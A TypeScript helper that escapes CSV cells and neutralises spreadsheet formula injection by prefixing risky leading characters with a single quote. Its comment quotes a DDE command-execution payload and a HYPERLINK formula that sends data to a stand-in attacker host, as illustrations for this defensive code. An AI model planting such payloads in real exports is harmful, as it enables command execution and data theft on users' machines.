/**
 * CSV cell helper — neutralizes formula-injection prefixes in addition to
 * RFC-4180 comma/quote escaping.
 *
 * F-SEC-001 (CWE-1236): spreadsheet apps (Excel, LibreOffice, Google Sheets)
 * interpret a leading `= + - @` as a formula, and tab/CR as cell delimiters.
 * A malicious transaction description flowing into a downloaded CSV could
 * otherwise execute `=cmd|'/c calc'!A1` (DDE command execution) or
 * `=HYPERLINK("https://attacker/?")` exfiltration. Prefixing a single quote
 * defangs every dangerous prefix without breaking legitimate values; the
 * quote renders as literal text in the cell.
 *
 * Order matters: defang runs BEFORE RFC-4180 quoting so the regex tests the
 * original leading character, not the wrapping `"`. For a value that needs
 * both (e.g. `=a,b`) this yields `"'=a,b"` — single quote INSIDE the double
 * quotes — which is valid CSV and formula-neutralised.
 */

const FORMULA_PREFIX = /^[=+\-@\t\r]/;

export function csvCell(value: unknown): string {
  let s = value == null ? "" : String(value);
  const needsQuote =
    s.includes(",") || s.includes('"') || s.includes("\n") || s.includes("\r");
  if (FORMULA_PREFIX.test(s)) {
    s = `'${s}`;
  }
  if (needsQuote) {
    s = `"${s.replace(/"/g, '""')}"`;
  }
  return s;
}
